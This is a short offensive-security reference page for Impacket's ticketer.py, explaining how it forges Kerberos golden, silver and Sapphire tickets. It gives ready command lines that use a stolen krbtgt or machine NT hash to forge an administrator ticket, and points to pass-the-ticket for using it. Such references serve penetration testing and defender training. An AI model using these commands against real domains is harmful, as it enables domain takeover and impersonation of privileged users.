---
authors: ShutdownRepo
category: impacket
---

# ticketer.py

[ticketer.py](https://github.com/fortra/impacket/blob/master/examples/ticketer.py) forges Kerberos [golden and silver tickets](https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets) offline. With the `krbtgt` key it forges a golden ticket (TGT) for any user/groups; with a service account key it forges a silver ticket (ST) for a specific service. It also supports **Sapphire** tickets (`-impersonate`) and requesting+cloning a real ticket (`-request`).

## Usage

* positional `target`: the username for the forged ticket.
* `-nthash`/`-aesKey` + `-domain` + `-domain-sid`: the signing key and domain context.
* `-spn SPN`: forge a **silver** ticket for that service (omit for a **golden** TGT).
* `-groups`, `-user-id`, `-extra-sid`, `-extra-pac`, `-duration`: PAC contents.
* `-impersonate USER`: **Sapphire** ticket (S4U2self+U2U to embed a real user's PAC).
* `-request -user ... -password ...`: request a real ticket and clone it (stealthier PAC).

```bash
# Golden ticket (needs the krbtgt key + domain SID)
ticketer.py -nthash '<krbtgt NT>' -domain-sid 'S-1-5-21-...' -domain 'domain.local' 'administrator'
```

```bash
# Silver ticket for CIFS on a host
ticketer.py -nthash '<machine NT>' -domain-sid 'S-1-5-21-...' -domain 'domain.local' -spn 'cifs/host.domain.local' 'administrator'
```

> [!TIP]
> Use the ticket via `KRB5CCNAME` + [Pass-the-Ticket](https://www.thehacker.recipes/ad/movement/kerberos/ptt). See [forged tickets](https://www.thehacker.recipes/ad/movement/kerberos/forged-tickets).
